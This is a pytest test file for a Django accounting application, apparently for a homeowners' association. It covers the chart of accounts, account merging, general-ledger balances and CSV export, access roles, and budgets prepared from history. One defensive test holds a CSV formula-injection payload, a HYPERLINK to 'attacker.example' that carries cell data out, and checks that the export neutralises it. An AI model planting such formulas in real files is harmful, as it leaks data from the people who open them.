"""The chart of accounts, the general ledger and next year's budget from a
historic budget (0.54.0, owner-approved).

One list of accounts (number, name, type, fund, parent) over the places that
hold account labels (owner-account lines, books categories, expense lines,
bank accounts, the historic mapping); no two accounts share a number; an
account is renamed or renumbered in place and its history follows it;
retired accounts leave new choices. The general ledger lists every posting
of the one journal with a running balance per account. Fictional data only.
"""

from __future__ import annotations

import datetime

import pytest
import time_machine
from django.core.exceptions import PermissionDenied
from django.db import IntegrityError, transaction
from django.urls import reverse

from audit.models import AuditEvent
from community.models import Role
from community.tests.factories import LotFactory, make_member
from core.policy import SYSTEM
from ledger import accounting, budget_prep, chart
from ledger.books import coding, funds, general_ledger
from ledger.books.models import Fund, GLCategory, LineSign
from ledger.historic import services as historic
from ledger.models import (
    AccountingSetup,
    BankConnection,
    BankTransaction,
    Budget,
    BudgetLine,
    BudgetStatus,
    ChartAccount,
)
from ledger.tests import historic_helpers as h
from operations import services as ops
from operations.models import ExpenseCategory

pytestmark = pytest.mark.django_db

TODAY = datetime.datetime(2026, 11, 15, 12, tzinfo=datetime.UTC)
START = datetime.date(2026, 9, 30)


@pytest.fixture(autouse=True)
def today():
    with time_machine.travel(TODAY, tick=False):
        yield


def _bank(conn, day, cents, text, n=[0]):  # noqa: B006 - a counter for unique ids
    n[0] += 1
    return BankTransaction.objects.create(
        connection=conn,
        bank_id=f"coa{n[0]}",
        posted_on=day,
        amount_cents=cents,
        description=text,
        source="csv",
    )


@pytest.fixture
def w():
    funds.ensure_default_categories()
    board = make_member(board=True)
    board2 = make_member(board=True)
    manager = make_member(roles=[Role.MANAGER])
    auditor = make_member(roles=[Role.AUDITOR])
    lot = LotFactory(street_address="7 Chart Lane")
    owner = make_member(lots=[lot])
    setup = AccountingSetup.get()
    setup.opening_cash_on = START
    setup.opening_cash_cents = 100000
    setup.save()
    op = BankConnection.objects.create(provider="file", display_name="Operating", created_by=board)
    funds.save_account(
        op, fund=Fund.OPERATING, is_primary=True, opening_balance_cents=100000, actor=SYSTEM
    )
    return {
        "board": board,
        "board2": board2,
        "manager": manager,
        "auditor": auditor,
        "owner": owner,
        "op": op,
    }


def _number(n):
    return ChartAccount.objects.get(number=n)


def _code_fees(w, *amounts):
    rule = coding.save_rule(
        name="SERVICE CHARGE",
        contains="SERVICE CHARGE",
        sign=LineSign.OUT,
        category=GLCategory.objects.get(key="bank_fees"),
        actor=w["board"],
        apply_now=False,
    )
    for i, cents in enumerate(amounts):
        _bank(w["op"], datetime.date(2026, 10, 6 + i), -cents, "MONTHLY SERVICE CHARGE")
    coding.apply_rules()
    return rule


# --- One list, one number per account --------------------------------------------------------


def test_the_chart_holds_every_account_the_books_name(w):
    chart.sync()
    labels = {a.label for a in ChartAccount.objects.all()}
    for label in AccountingSetup.get().accounts().values():
        assert label in labels
    for c in GLCategory.objects.all():
        assert c.account in labels
    for fixed in (funds.PAYABLE_ACCOUNT, funds.INTERFUND_ACCOUNT, funds.OPENING_EQUITY):
        assert ChartAccount.objects.get(number=fixed.split()[0]).fixed
    assert _number("4000").kind == "income"
    assert _number("2100").kind == "liability"
    assert _number("1000").kind == "asset"
    # Syncing again adds nothing.
    count = ChartAccount.objects.count()
    chart.sync()
    assert ChartAccount.objects.count() == count


def test_a_contested_number_is_kept_once_and_the_other_needs_one():
    """The owner's case: their own 5300 Administration (an expense line from
    the management company) and the books' seeded 5300 Insurance, when the
    chart is first built: the expense line keeps the number."""
    funds.ensure_default_categories()
    ExpenseCategory.objects.create(code="5300", name="Administration")
    chart.sync()
    assert _number("5300").name == "Administration"
    insurance = ChartAccount.objects.get(found_as="5300 Insurance")
    assert insurance.number is None
    needs = chart.needs_number()
    assert [(n["account"].pk, n["wanted"], n["holder"].name) for n in needs] == [
        (insurance.pk, "5300", "Administration")
    ]


def test_the_database_refuses_a_second_account_with_a_number(w):
    chart.sync()
    with pytest.raises(IntegrityError), transaction.atomic():
        ChartAccount.objects.create(number="6100", name="Something else", kind="expense")


def test_no_code_path_creates_a_duplicate_number(w):
    board = w["board"]
    chart.sync()
    with pytest.raises(chart.ChartError, match="already Bank fees"):
        chart.add(number="6100", name="Snow", kind="expense", actor=board)
    other = chart.add(number="6110", name="Snow", kind="expense", actor=board)
    with pytest.raises(chart.ChartError, match="already Bank fees"):
        chart.update(other, number="6100", name="Snow", actor=board)
    with pytest.raises(chart.ChartError):
        chart.claim("6100 Snow")
    with pytest.raises(funds.BooksError, match="already Bank fees"):
        funds.save_category(name="Snow", account="6100 Snow", kind="expense", actor=board)
    with pytest.raises(ops.OperationsError, match="already Bank fees"):
        ops.save_category(code="6100", name="Snow", actor=board)
    with pytest.raises(accounting.AccountingError, match="already Bank fees"):
        accounting.save_setup(
            gl_accounts="late_fee = 6100 Late fee income",
            opening_cash_cents=100000,
            opening_cash_on=START,
            actor=board,
        )
    conn = BankConnection.objects.create(provider="file", display_name="Second", created_by=board)
    with pytest.raises(funds.BooksError, match="already Bank fees"):
        funds.save_account(
            conn,
            fund=Fund.RESERVE,
            gl_account="6100 Second bank",
            opening_balance_cents=0,
            actor=board,
        )
    assert ChartAccount.objects.filter(number="6100").count() == 1
    assert not ExpenseCategory.objects.filter(code="6100").exists()
    # Through the page: refused with the message, nothing added.
    client = _client(board)
    r = client.post(
        reverse("chart_of_accounts"),
        {"action": "add", "number": "6100", "name": "Snow", "kind": "expense"},
        follow=True,
    )
    assert "already Bank fees" in r.content.decode()
    assert ChartAccount.objects.filter(number="6100").count() == 1


def test_the_same_number_with_a_new_name_renames_the_account(w):
    """Changing an expense line's name renames its account everywhere."""
    board = w["board"]
    line = ops.save_category(code="5150", name="Pond", actor=board)
    category = funds.save_category(
        name="Pond by bank debit", account="5150 Pond", kind="expense", actor=board
    )
    ops.update_category(line, name="Pond and fountain", active=True, actor=board)
    category.refresh_from_db()
    assert category.account == "5150 Pond and fountain"
    assert _number("5150").name == "Pond and fountain"


def test_numbers_follow_the_type(w):
    with pytest.raises(chart.ChartError, match="start with 5 to 9"):
        chart.add(number="4300", name="Postage", kind="expense", actor=w["board"])


def test_parents_nest_and_cannot_loop(w):
    board = w["board"]
    chart.sync()
    top = _number("5000")  # a new install's standard heading
    admin = chart.add(number="5500", name="Administration", kind="expense", parent=top, actor=board)
    postage = chart.add(number="5510", name="Postage", kind="expense", parent=admin, actor=board)
    assert {top.pk, admin.pk, postage.pk} <= chart.descendant_ids(top)
    assert chart.descendant_ids(admin) == {admin.pk, postage.pk}
    depth = {a.number: d for a, d in chart.tree()}
    assert (depth["5000"], depth["5500"], depth["5510"]) == (0, 1, 2)
    with pytest.raises(chart.ChartError, match="under itself"):
        chart.update(top, number="5000", name="Operating expenses", parent=postage, actor=board)
    income = _number("4000")
    with pytest.raises(chart.ChartError, match="same type"):
        chart.update(postage, number="5510", name="Postage", parent=income, actor=board)


def test_the_books_own_accounts_keep_their_number(w):
    chart.sync()
    payable = _number("2100")
    with pytest.raises(chart.ChartError, match="books' own"):
        chart.update(payable, number="2110", name="Accounts payable", actor=w["board"])
    with pytest.raises(chart.ChartError, match="cannot be retired"):
        chart.retire(payable, actor=w["board"])


# --- Retire ------------------------------------------------------------------------------------


def test_retiring_hides_an_account_from_new_choices(w):
    board = w["board"]
    postage = chart.add(
        number="5310", name="Postage", kind="expense", for_expenses=True, actor=board
    )
    line = ExpenseCategory.objects.get(code="5310")
    assert line.active
    assert postage in chart.choices("expense")
    assert "5310 Postage" in historic.chart_accounts()["expense"]
    chart.retire(postage, actor=board)
    line.refresh_from_db()
    assert not line.active
    assert postage not in chart.choices("expense")
    assert postage not in chart.choices()
    assert "5310 Postage" not in historic.chart_accounts()["expense"]
    with pytest.raises(PermissionError):
        postage.delete()
    chart.reactivate(postage, actor=board)
    assert postage in chart.choices("expense")
    events = AuditEvent.objects.filter(action="chart.account_retired")
    assert events.count() == 1
    assert events.get().metadata == {"account_id": postage.pk, "number": "5310", "name": "Postage"}


def test_an_account_in_use_by_owner_accounts_or_a_rule_cannot_be_retired(w):
    _code_fees(w, 1500)
    chart.sync()
    with pytest.raises(chart.ChartError, match="owner accounts"):
        chart.retire(_number("4100"), actor=w["board"])
    with pytest.raises(chart.ChartError, match="coding rule"):
        chart.retire(_number("6100"), actor=w["board"])


def test_choices_by_type_and_fund(w):
    board = w["board"]
    reserve = chart.add(
        number="5900", name="Reserve projects", kind="expense", fund="reserve", actor=board
    )
    assert reserve in chart.choices("expense", fund="reserve")
    assert reserve not in chart.choices("expense", fund="operating")
    assert all(a.kind == "expense" for a in chart.choices("expense"))
    kinds = {a.kind for a in chart.choices(["income", "asset"])}
    assert kinds == {"income", "asset"}
    numbers = [a.number for a in chart.choices() if a.number]
    assert numbers == sorted(numbers)


# --- The owner's 5300 / 5400 case end to end ---------------------------------------------------


def _client(user):
    from django.test import Client

    client = Client()
    client.force_login(user)
    return client


def _historic_package():
    tables = h.quarter(["2025-07", "2025-08", "2025-09"])
    tables["lines"].append(h.line("2025-08", "operating", "expense", "insurance", "1200.00"))
    tables["lines"].append(
        h.line("2025-08", "operating", "expense", "admin-fees", "300.00", name="Administration")
    )
    tables["budgets"] = [
        h.budget_row(2025, None, "operating", "expense", "insurance", "4800.00"),
        h.budget_row(2025, None, "operating", "expense", "admin-fees", "3600.00"),
        h.budget_row(2025, None, "operating", "expense", "lawn-care", "12000.00"),
        h.budget_row(2025, None, "operating", "income", "assessments", "79200.00"),
    ]
    return tables


def test_renumber_insurance_to_5400_and_give_administration_5300(w):
    """The owner's case in a couple of clicks: Insurance (5300 in the books'
    category and the expense line) moves to 5400, and Administration (the
    management company's 5300, found in the historic mapping) takes 5300.
    Postings, the category, the expense line, budget lines and the historic
    mapping follow."""
    board = w["board"]
    insurance_line = ExpenseCategory.objects.create(code="5300", name="Insurance")
    ExpenseCategory.objects.create(code="5100", name="Lawn care")
    budget = Budget.objects.create(fiscal_year=2027, status=BudgetStatus.DRAFT)
    budget_line = BudgetLine.objects.create(
        budget=budget,
        kind="expense",
        name="Insurance",
        category=insurance_line,
        annual_cents=480000,
    )
    # A premium paid by bank debit, coded to the books' Insurance category.
    insurance = GLCategory.objects.get(key="insurance")
    coding.code_line(
        _bank(w["op"], datetime.date(2026, 10, 9), -89375, "INSURANCE PREMIUM"),
        insurance,
        actor=board,
    )
    # The management company's 5300 Administration, mapped in the history.
    ChartAccount.objects.create(
        number=None, name="Administration", found_as="5300 Administration", kind="expense"
    )
    from ledger.historic.models import HistoricCategoryMap

    HistoricCategoryMap.objects.create(
        side="expense", category_code="admin-fees", account="5300 Administration"
    )
    historic.save_mapping(side="expense", code="insurance", account="5300 Insurance", actor=SYSTEM)
    historic.save_mapping(side="expense", code="lawn-care", account="5100 Lawn care", actor=SYSTEM)
    client = _client(board)
    page = client.get(reverse("chart_of_accounts")).content.decode()
    assert "Needs a number (1)" in page and "5300 is already Insurance" in page
    ins = _number("5300")
    # Click 1: renumber Insurance to 5400.
    r = client.post(
        reverse("chart_of_accounts"),
        {
            "action": "update",
            "account": ins.pk,
            "number": "5400",
            "name": "Insurance",
            "kind": "expense",
            "fund": "",
        },
    )
    assert r.status_code == 302
    admin = ChartAccount.objects.get(found_as="5300 Administration")
    # Click 2: give Administration 5300.
    client.post(
        reverse("chart_of_accounts"),
        {
            "action": "update",
            "account": admin.pk,
            "number": "5300",
            "name": "Administration",
            "kind": "expense",
            "fund": "",
        },
    )
    ins.refresh_from_db()
    admin.refresh_from_db()
    assert (ins.label, admin.label) == ("5400 Insurance", "5300 Administration")
    assert not chart.needs_number()
    insurance.refresh_from_db()
    insurance_line.refresh_from_db()
    budget_line.refresh_from_db()
    assert insurance.account == "5400 Insurance"
    assert (insurance_line.code, insurance_line.name) == ("5400", "Insurance")
    assert budget_line.category.code == "5400"
    maps = historic.mapping()
    assert maps[("expense", "insurance")] == "5400 Insurance"
    assert maps[("expense", "admin-fees")] == "5300 Administration"
    # The premium coded before keeps its stored label and shows under 5400.
    lines = accounting.journal_lines(datetime.date(2026, 10, 1), datetime.date(2026, 10, 31))
    accounts = {x.account for x in lines}
    assert "5400 Insurance" in accounts and "5300 Insurance" not in accounts
    gl = general_ledger.build(
        start=datetime.date(2026, 10, 1),
        end=datetime.date(2026, 10, 31),
        basis="accrual",
        account=ins,
    )
    assert [b.label for b in gl["blocks"]] == ["5400 Insurance"]
    assert gl["blocks"][0].rows[0].debit == 89375
    # Audited by number and name, never a person.
    event = AuditEvent.objects.filter(action="chart.account_changed").order_by("id").first()
    assert event.metadata["number"] == "5400" and event.metadata["old_number"] == "5300"
    assert event.metadata["what"] == "renumbered"
    # 5300 now means Administration; Insurance's old label still finds it.
    assert chart.resolve("5300 Insurance").pk == ins.pk
    assert chart.resolve("5300 Administration").pk == admin.pk


def test_renumbering_keeps_history_in_the_statements(w):
    board = w["board"]
    _code_fees(w, 1500)
    fees = _number("6100")
    chart.update(fees, number="6120", name="Bank service charges", actor=board)
    assert GLCategory.objects.get(key="bank_fees").account == "6120 Bank service charges"
    _bank(w["op"], datetime.date(2026, 10, 20), -2500, "MONTHLY SERVICE CHARGE")
    coding.apply_rules()
    from ledger.books import journal

    totals = journal.activity(datetime.date(2026, 10, 1), datetime.date(2026, 10, 31))
    expense = totals.by_kind("expense")
    assert expense == {"6120 Bank service charges": 4000}


# --- General ledger ---------------------------------------------------------------------------


def test_general_ledger_running_balance_filters_and_totals(w):
    board = w["board"]
    _code_fees(w, 1500, 2500)
    gl = general_ledger.build(
        start=datetime.date(2026, 10, 1), end=datetime.date(2026, 10, 31), basis="accrual"
    )
    assert gl["debit"] == gl["credit"]
    fees = next(b for b in gl["blocks"] if b.number == "6100")
    assert [r.balance for r in fees.rows] == [1500, 4000]
    assert (fees.opening, fees.debit, fees.closing) == (0, 4000, 4000)
    cash = next(b for b in gl["blocks"] if b.label.startswith("1005") or b.number == "1000")
    assert cash.opening == 100000 and cash.closing == 96000
    assert all(r.url == reverse("books_coding") for r in fees.rows)
    # From a later date: the balance before carries the first charge.
    later = general_ledger.build(
        start=datetime.date(2026, 10, 7), end=datetime.date(2026, 10, 31), basis="accrual"
    )
    fees = next(b for b in later["blocks"] if b.number == "6100")
    assert (fees.opening, [r.balance for r in fees.rows]) == (1500, [4000])
    # The account and its children.
    top = _number("6000")  # the standard heading
    chart.update(_number("6100"), number="6100", name="Bank fees", parent=top, actor=board)
    only = general_ledger.build(
        start=datetime.date(2026, 10, 1),
        end=datetime.date(2026, 10, 31),
        basis="accrual",
        account=top,
    )
    assert [b.number for b in only["blocks"]] == ["6100"]
    # Fund and source filters.
    reserve = general_ledger.build(
        start=datetime.date(2026, 10, 1),
        end=datetime.date(2026, 10, 31),
        basis="accrual",
        fund="reserve",
    )
    assert not reserve["blocks"]
    owner_only = general_ledger.build(
        start=datetime.date(2026, 10, 1),
        end=datetime.date(2026, 10, 31),
        basis="accrual",
        source="owner",
    )
    assert not any(b.number == "6100" for b in owner_only["blocks"])
    bank_only = general_ledger.build(
        start=datetime.date(2026, 10, 1),
        end=datetime.date(2026, 10, 31),
        basis="accrual",
        source="bank",
    )
    assert any(b.number == "6100" for b in bank_only["blocks"])


def test_general_ledger_page_and_csv(w):
    _code_fees(w, 1500)
    client = _client(w["auditor"])
    r = client.get(reverse("general_ledger"), {"start": "2026-10-01", "end": "2026-10-31"})
    page = r.content.decode()
    assert r.status_code == 200 and "<h1>General ledger</h1>" in page
    assert "6100 Bank fees" in page and 'class="stack-sm cols-even"' in page
    r = client.get(
        reverse("general_ledger_csv"),
        {"start": "2026-10-01", "end": "2026-10-31", "account": _number("6100").pk},
    )
    text = r.content.decode()
    assert r["Content-Type"].startswith("text/csv")
    assert text.splitlines()[0].startswith("Account number,Account,Date")
    assert "6100,Bank fees,2026-10-06,Bank" in text
    assert AuditEvent.objects.filter(action="books.general_ledger_exported").count() == 1
    # The supplementary basis is labelled.
    page = client.get(reverse("general_ledger"), {"basis": "modified_cash"}).content.decode()
    assert 'data-testid="gl-supplementary"' in page


def test_general_ledger_lists_historic_lines_apart(w):
    ExpenseCategory.objects.create(code="5100", name="Lawn care")
    historic.save_mapping(side="expense", code="lawn-care", account="5100 Lawn care", actor=SYSTEM)
    h.import_package(h.quarter(["2025-07", "2025-08", "2025-09"]), "2025-07", "2025-09", SYSTEM)
    gl = general_ledger.build(
        start=datetime.date(2025, 7, 1),
        end=datetime.date(2025, 9, 30),
        basis="accrual",
        source="historic",
    )
    lawn = next(b for b in gl["blocks"] if b.label == "5100 Lawn care")
    assert [r.debit for r in lawn.rows] == [100000, 100000, 100000]
    assert lawn.closing == 300000
    page = (
        _client(w["board"])
        .get(
            reverse("general_ledger"),
            {"start": "2025-07-01", "end": "2025-09-30", "source": "historic"},
        )
        .content.decode()
    )
    assert "imported and unaudited" in page
    # Never in the books' own postings.
    books = general_ledger.build(
        start=datetime.date(2025, 7, 1), end=datetime.date(2025, 9, 30), basis="accrual"
    )
    assert not books["blocks"]


# --- Who sees and who changes -------------------------------------------------------------------


def test_who_reads_and_who_changes_the_chart(w):
    chart.sync()
    add = {"action": "add", "number": "5320", "name": "Printing", "kind": "expense"}
    for who in ("manager", "auditor"):
        client = _client(w[who])
        page = client.get(reverse("chart_of_accounts")).content.decode()
        assert "<h1>Chart of accounts</h1>" in page and "6100" in page
        assert 'name="action" value="add"' not in page
        assert client.post(reverse("chart_of_accounts"), add).status_code == 403
        fees = _number("6100")
        r = client.post(
            reverse("chart_of_accounts"),
            {"action": "update", "account": fees.pk, "number": "6101", "name": "Bank fees"},
        )
        assert r.status_code == 403
        for name in ("general_ledger", "general_ledger_csv"):
            assert client.get(reverse(name)).status_code == 200
    assert not ChartAccount.objects.filter(number__in=["5320", "6101"]).exists()
    owner = _client(w["owner"])
    for name in ("chart_of_accounts", "general_ledger", "general_ledger_csv"):
        assert owner.get(reverse(name)).status_code in (403, 404)
    assert owner.post(reverse("chart_of_accounts"), add).status_code in (403, 404)
    board = _client(w["board"])
    assert board.post(reverse("chart_of_accounts"), add).status_code == 302
    assert _number("5320").name == "Printing"
    event = AuditEvent.objects.get(action="chart.account_added")
    assert event.metadata["number"] == "5320"


def test_accounting_links_the_chart_and_the_ledger_and_the_old_list_redirects(w):
    client = _client(w["manager"])
    page = client.get(reverse("accounting")).content.decode()
    assert reverse("chart_of_accounts") in page and reverse("general_ledger") in page
    assert client.get(reverse("accounting_lines"))["Location"] == reverse("chart_of_accounts")
    # The Accounting menu entry is current on both pages.
    page = client.get(reverse("chart_of_accounts")).content.decode()
    assert 'aria-current="page"' in page


def test_the_setup_wizard_books_step_links_the_chart():
    from community.setup import STEPS

    books = next(s for s in STEPS if s.key == "books")
    assert any(name == "chart_of_accounts" for _l, name, _p in books.links)


# --- Next year's budget from a historic budget ---------------------------------------------------


def _import_history():
    ExpenseCategory.objects.create(code="5100", name="Lawn care")
    for side, code, account in (
        ("expense", "lawn-care", "5100 Lawn care"),
        ("expense", "insurance", "5300 Insurance"),
        ("income", "assessments", AccountingSetup.get().accounts()["assessment"]),
    ):
        historic.save_mapping(side=side, code=code, account=account, actor=SYSTEM)
    pkg = _historic_package()
    pkg["budgets"] = pkg["budgets"][:1] + pkg["budgets"][2:]  # insurance, lawn, assessments
    h.import_package(pkg, "2025-07", "2025-09", SYSTEM)


def test_a_historic_row_without_an_expense_line_is_listed_first(w, settings):
    _import_history()
    plan = budget_prep.historic_plan(2025)
    assert [r["account"] for r in plan["needs"]] == ["5300 Insurance"]
    with pytest.raises(budget_prep.BudgetPrepError, match="5300 Insurance"):
        budget_prep.prepare_from_historic(2025, actor=w["board"])
    assert not Budget.objects.filter(fiscal_year=2026).exists()


def test_prepare_next_years_budget_from_the_historic_budget(w):
    _import_history()
    client = _client(w["board"])
    page = client.get(reverse("budget_prepare_historic", args=[2025])).content.decode()
    assert "Choose an expense line (1)" in page and "Make 5300 Insurance an expense line" in page
    r = client.post(
        reverse("budget_prepare_historic", args=[2025]),
        {"line:5300 Insurance": budget_prep.NEW_LINE, "increase": "0"},
    )
    assert r.status_code == 302, r
    budget = Budget.objects.get(fiscal_year=2026)
    lines = {
        (x.kind, x.category.code if x.category else x.income_source): x.annual_cents
        for x in budget.lines.select_related("category")
    }
    assert lines[("expense", "5300")] == 480000
    assert lines[("expense", "5100")] == 1200000
    assert lines[("income", "assessments")] >= 480000 + 1200000
    assert ExpenseCategory.objects.get(code="5300").name == "Insurance"
    assert AuditEvent.objects.filter(action="budget.prepared_from_historic").count() == 1


def test_choosing_an_existing_expense_line_for_a_historic_row(w):
    _import_history()
    lawn = ExpenseCategory.objects.get(code="5100")
    budget = budget_prep.prepare_from_historic(
        2025, chosen={"5300 Insurance": str(lawn.pk)}, increase_bp=1000, actor=w["board"]
    )
    line = budget.lines.get(category=lawn)
    assert line.annual_cents == (1200000 + 480000) * 11 // 10


def test_preparing_from_history_is_the_boards(w):
    _import_history()
    for who in ("manager", "auditor", "owner"):
        r = _client(w[who]).post(reverse("budget_prepare_historic", args=[2025]), {})
        assert r.status_code in (403, 404)
    assert not Budget.objects.filter(fiscal_year=2026).exists()


def test_general_ledger_csv_text_cells_never_run_as_formulas():
    """Exposure review 0.54.0 (EXP-001): a memo typed by someone else must not
    run as a spreadsheet formula when the CSV is opened (C5)."""
    import types

    from core.policy import SYSTEM
    from ledger.books import general_ledger as gl

    row = types.SimpleNamespace(
        date=datetime.date(2026, 11, 1),
        journal="Bank",
        ref="=1+1",
        memo='=HYPERLINK("https://attacker.example/?"&A1,"details")',
        fund="operating",
        debit=100,
        credit=0,
        balance=100,
        lot_number="",
    )
    block = types.SimpleNamespace(
        number="5300", name="@Admin", opening=0, rows=[row], debit=100, credit=0, closing=100
    )
    out = gl.export_csv({"blocks": [block]}, actor=SYSTEM).decode()
    assert '"=HYPERLINK' not in out and ",=HYPERLINK" not in out
    assert ",=1+1," not in out and ",@Admin," not in out


def test_general_ledger_refuses_a_non_number_account(client, w):
    client.force_login(w["board"])
    assert client.get(reverse("general_ledger"), {"account": "abc"}).status_code == 404


# --- Merging an account into another, and the standard headings (D152) ---------------


def _code_insurance(w, cents):
    coding.save_rule(
        name="INSURANCE CO",
        contains="INSURANCE CO",
        sign=LineSign.OUT,
        category=GLCategory.objects.get(key="old_insurance"),
        actor=w["board"],
        apply_now=False,
    )
    _bank(w["op"], datetime.date(2026, 10, 9), -cents, "INSURANCE CO PREMIUM")
    coding.apply_rules()


def _owners_case(w):
    """The owner's case: an account found in the books with a number another
    account already has (here a category written before the chart, "6100
    Insurance claims", while 6100 is Bank fees) needs a number; the board
    would rather fold it into its own insurance account, 5450."""
    chart.sync()
    GLCategory.objects.create(
        key="old_insurance", name="Insurance (old)", account="6100 Insurance claims", kind="expense"
    )
    chart.sync()
    source = ChartAccount.objects.get(found_as="6100 Insurance claims")
    target = chart.add(
        number="5450",
        name="Property insurance",
        kind="expense",
        for_expenses=True,
        actor=w["board"],
    )
    return source, target


def test_merge_moves_every_place_and_its_history(w):
    source, target = _owners_case(w)
    _code_insurance(w, 120000)
    assert [n["account"].pk for n in chart.needs_number()] == [source.pk]
    chart.merge(source, target, actor=w["board"])
    source.refresh_from_db()
    assert source.merged_into_id == target.pk and not source.active
    assert chart.needs_number() == []
    assert GLCategory.objects.get(key="old_insurance").account == "5450 Property insurance"
    assert chart.resolve("6100 Insurance claims").pk == target.pk
    # The lines coded before the merge report under the account merged into.
    built = general_ledger.build(
        start=datetime.date(2026, 10, 1), end=datetime.date(2026, 10, 31), basis="accrual"
    )
    block = next(b for b in built["blocks"] if b.number == "5450")
    assert block.debit == 120000
    assert not any(b.label == "6100 Insurance claims" for b in built["blocks"])
    # Nothing is offered under the old account any more.
    assert source.pk not in {a.pk for a in chart.choices("expense")}
    event = AuditEvent.objects.get(action="chart.account_merged")
    assert event.metadata["into_number"] == "5450" and event.metadata["account_id"] == source.pk
    with pytest.raises(chart.ChartError, match="merged into"):
        chart.reactivate(source, actor=w["board"])


def test_merge_takes_or_switches_off_the_expense_line(w):
    board = w["board"]
    chart.sync()
    roof = chart.add(
        number="5710", name="Roof repairs", kind="expense", for_expenses=True, actor=board
    )
    repairs = chart.add(number="5720", name="Repairs", kind="expense", actor=board)
    # The target has no expense line: the source's becomes its line.
    chart.merge(roof, repairs, actor=board)
    line = ExpenseCategory.objects.get(code="5720")
    assert (line.name, line.active) == ("Repairs", True)
    # Both have one: the source's is switched off, its invoices keep it.
    paint = chart.add(number="5730", name="Paint", kind="expense", for_expenses=True, actor=board)
    chart.merge(paint, repairs, actor=board)
    assert not ExpenseCategory.objects.get(code="5730").active
    assert ExpenseCategory.objects.get(code="5720").active
    assert chart.expense_category_of(repairs).code == "5720"


def test_merge_refusals(w):
    board = w["board"]
    chart.sync()
    with pytest.raises(chart.ChartError, match="same type"):
        chart.merge(_number("4500"), _number("6100"), actor=board)
    other = chart.add(number="2200", name="Other payables", kind="liability", actor=board)
    with pytest.raises(chart.ChartError, match="books' own"):
        chart.merge(ChartAccount.objects.get(number="2100"), other, actor=board)
    with pytest.raises(chart.ChartError, match="another account"):
        chart.merge(other, other, actor=board)
    for who in ("manager", "auditor", "owner"):
        with pytest.raises(PermissionDenied):
            chart.merge(_number("6400"), _number("6100"), actor=w[who])
    assert not AuditEvent.objects.filter(action="chart.account_merged").exists()


def test_merge_from_the_page_is_the_boards(w):
    source, target = _owners_case(w)
    post = {"action": "merge", "account": source.pk, "into": target.pk}
    page = _client(w["board"]).get(reverse("chart_of_accounts")).content.decode()
    assert f'data-testid="needs-merge-{source.pk}"' in page and "Merge into it" in page
    assert _client(w["manager"]).post(reverse("chart_of_accounts"), post).status_code == 403
    assert _client(w["owner"]).post(reverse("chart_of_accounts"), post).status_code in (403, 404)
    assert ChartAccount.objects.get(pk=source.pk).merged_into_id is None
    assert _client(w["board"]).post(reverse("chart_of_accounts"), post).status_code == 302
    page = _client(w["board"]).get(reverse("chart_of_accounts")).content.decode()
    assert "Needs a number" not in page and "merged into 5450 Property insurance" in page


def test_the_chart_matches_a_books_default_to_the_same_name_instead_of_a_duplicate():
    """The owner's request: the books' Insurance links to the existing
    Insurance account rather than asking for a number."""
    funds.ensure_default_categories()
    ExpenseCategory.objects.create(code="5300", name="Administration")
    ExpenseCategory.objects.create(code="5400", name="Insurance")
    ExpenseCategory.objects.create(code="5600", name="Lawn Care")
    ExpenseCategory.objects.create(code="5700", name="Utilities")
    chart.sync()
    assert chart.needs_number() == []
    assert chart.resolve("5300 Insurance").label == "5400 Insurance"
    assert chart.resolve("5600 Utilities").label == "5700 Utilities"
    assert chart.canonical("5300 Insurance") == "5400 Insurance"


def test_a_new_chart_has_the_standard_headings(w):
    chart.sync()
    heads = {
        a.number: a
        for a in ChartAccount.objects.filter(number__in=["5000", "6000", "7000", "8000"])
    }
    assert sorted(heads) == ["5000", "6000"]  # a heading only where an account needs one
    for a in ChartAccount.objects.filter(kind="expense", active=True).exclude(number__in=heads):
        assert a.parent_id == heads[a.number[0] + "000"].pk, a.label
    page = _client(w["board"]).get(reverse("chart_of_accounts")).content.decode()
    # One folded group per type (WT-020), headed by the type.
    assert 'data-testid="chart-type-group"' in page and "<strong>Income</strong>" in page


def test_grouping_adds_headings_keeps_the_boards_parents_and_is_idempotent(w):
    board = w["board"]
    chart.sync()
    roof = chart.add(number="7100", name="Roof replacement", kind="expense", actor=board)
    mine = chart.add(
        number="5150", name="Pond pumps", kind="expense", parent=_number("6000"), actor=board
    )
    loose = chart.add(number="5160", name="Fountain", kind="expense", actor=board)
    r = _client(board).post(reverse("chart_of_accounts"), {"action": "group"})
    assert r.status_code == 302
    roof.refresh_from_db()
    mine.refresh_from_db()
    loose.refresh_from_db()
    assert roof.parent.label == "7000 Reserve expenditures"
    assert mine.parent.number == "6000"  # the board's choice stays
    assert loose.parent.number == "5000"
    assert chart.group(actor=board) == (0, 0)
    assert AuditEvent.objects.filter(action="chart.grouped").count() == 2
    assert (
        _client(w["manager"]).post(reverse("chart_of_accounts"), {"action": "group"}).status_code
        == 403
    )


def test_the_demo_and_simulation_expense_lines_need_no_number():
    from community.management.commands.seed_demo_operations import DEMO_EXPENSE_LINES
    from regression.simulation.scenario.setup import CATEGORIES

    funds.ensure_default_categories()
    for code, name in (*DEMO_EXPENSE_LINES, *CATEGORIES):
        ExpenseCategory.objects.get_or_create(code=code, defaults={"name": name})
    chart.sync()
    assert chart.needs_number() == []


def test_a_bank_account_must_sit_on_an_asset_account(w):
    """CodeRabbit sweep (ledger-money-1): naming an existing income account
    for a bank is refused, so its opening balance is never read as income."""
    board = w["board"]
    chart.sync()
    income = chart.add(number="4790", name="Sundry income", kind="income", actor=board)
    conn = BankConnection.objects.create(provider="file", display_name="Third", created_by=board)
    with pytest.raises(funds.BooksError, match="not an asset account"):
        funds.save_account(
            conn,
            fund=Fund.OPERATING,
            gl_account=income.label,
            opening_balance_cents=0,
            actor=board,
        )


def test_merging_into_a_grandchild_keeps_every_account_in_the_chart(w):
    """CodeRabbit sweep: A over B over C, A merged into C, made B and C each other's parent."""
    made, parent = [], None
    for number in ("5910", "5911", "5912"):
        account = chart.add(
            number=number, name=f"Level {number}", kind="expense", parent=parent, actor=w["board"]
        )
        made.append(account)
        parent = account
    top, middle, leaf = made
    chart.merge(top, leaf, actor=w["board"])
    middle.refresh_from_db()
    leaf.refresh_from_db()
    assert middle.parent_id == leaf.pk and leaf.parent_id is None
